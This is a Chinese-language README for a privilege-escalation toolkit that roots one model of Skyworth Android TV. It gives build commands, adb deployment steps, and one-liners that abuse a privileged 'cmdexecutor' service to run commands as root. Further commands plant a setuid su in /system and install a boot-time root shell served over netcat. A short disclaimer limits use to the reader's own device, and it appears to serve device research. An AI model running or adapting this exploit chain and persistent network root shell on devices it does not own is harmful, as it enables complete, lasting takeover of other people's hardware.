# rootchain：从 shell 到 root 的最小实现

这套东西只做一件事：**在创维 65G5D（`1AA45_G5D` / `PPR1.180610.011.20241227`）上拿到 uid 0**。
完整来龙去脉见 [docs/devices/skyworth-65g5d/root.md](../../docs/devices/skyworth-65g5d/root.md)。

> 只适用于自有设备本地评估。别人的机器不要碰；发现同类问题先报厂商。

## 文件

| 文件 | 作用 | 编译产物 |
| --- | --- | --- |
| `payload.c` | 注入 uid 1000 进程的 `.so`，读命令 → 连 `cmdexecutor` → 回写结果 | `libpayload.so` |
| `cexec.c` | `cmdexecutor` 客户端，用来验证协议与 uid 校验 | `cexec` |
| `remount.c` | `mount(2)` 重挂 `/` 为 rw / ro（`-DRO` 编出 ro 版） | `rwmount` / `romount` |
| `su.c` | 1.5 KB 静态 setuid su（注意：从 adb shell 起是「半个 root」） | `su` |
| `rootrun.sh` | 设备端一键跑：V7 chmod → 换库 → 冷启动 → 收输出 → 还原 | — |
| `rshd.rc` | 开机自启的 root shell（init 服务 + toybox netcat） | — |

## 编译

目标是 32 位 Android 9，全部**纯 syscall、无 libc**：

```bash
CLANG="clang --target=armv7a-linux-androideabi -nostdlib -fuse-ld=lld -O2 -fno-builtin"

$CLANG -shared -fPIC -o libpayload.so payload.c
$CLANG -static -o cexec   cexec.c
$CLANG -static -o rwmount remount.c
$CLANG -static -DRO -o romount remount.c
$CLANG -static -o su      su.c
```

推上去：

```bash
adb push libpayload.so cexec rwmount romount su rootrun.sh /data/local/tmp/
adb shell chmod 755 /data/local/tmp/{cexec,rwmount,romount,su}
```

## 用

```bash
# 1) 一次性 root 命令（内部走 V7 → V8 → V9）
adb shell "sh /data/local/tmp/rootrun.sh 'id; mount | grep \" / \"'"

# 2) 永久化：在 root 会话里重挂 / 为 rw，然后装 su / rshd.rc
adb shell "sh /data/local/tmp/rootrun.sh '/data/local/tmp/rwmount; \
  cat /data/local/tmp/su > /system/bin/su; chown 0:0 /system/bin/su; \
  chmod 4755 /system/bin/su; sync; /data/local/tmp/romount'"

# 3) 开机自启的 root shell（重启后生效）
adb push rshd.rc /data/local/tmp/rshd.rc
adb shell "sh /data/local/tmp/rootrun.sh '/data/local/tmp/rwmount; \
  cat /data/local/tmp/rshd.rc > /system/etc/init/rshd.rc; \
  chown 0:0 /system/etc/init/rshd.rc; chmod 0644 /system/etc/init/rshd.rc; \
  sync; /data/local/tmp/romount'"
adb reboot
adb shell getprop init.svc.rshd        # running
```

## 边界（别被 `su` 骗了）

| 通道 | uid | CapEff | 说明 |
| --- | --- | --- | --- |
| `cmdexecutor` | 0 | 满 | 真正的一次性 root，但 gid 是 1000 |
| `rshd`（init） | 0 | `3fffffffff` | 真 root，gid 0，开机就有 |
| `su`（adb shell 起） | 0 | `0`（`CapBnd=0xc0`） | 读不了 root 文件，写不了 system 目录 |
| `su`（App 起） | 0 | 满 | 应用的 bounding set 是完整的 |

原因在 adbd：非 root 的 adbd `drop_privileges()` 会把 bounding set 砍到只剩
`CAP_SETUID|CAP_SETGID`，子进程再怎么 setuid(0) 也拿不到 `CAP_DAC_OVERRIDE`。

## 注意

- **会改 `/system`**：本机没有 dm-verity / AVB，所以改完是持久的；固件升级可能覆盖。
- 时序敏感：`am start` 到 `dlopen` 之间要等够（脚本里 `sleep 8`），设备慢就调大。
- 目标应用的 `<hash>` 目录每次重装会变，`rootrun.sh` 用 `ls -d` 现取。
- `cmdexecutor` 回包后**不关连接**：收完首包后 `recv` 必须带 `MSG_DONTWAIT`，否则卡死。
- 用完后把 `/` 挂回 `ro`（`romount`），并且在 `docs` 里记下留了哪两个文件。
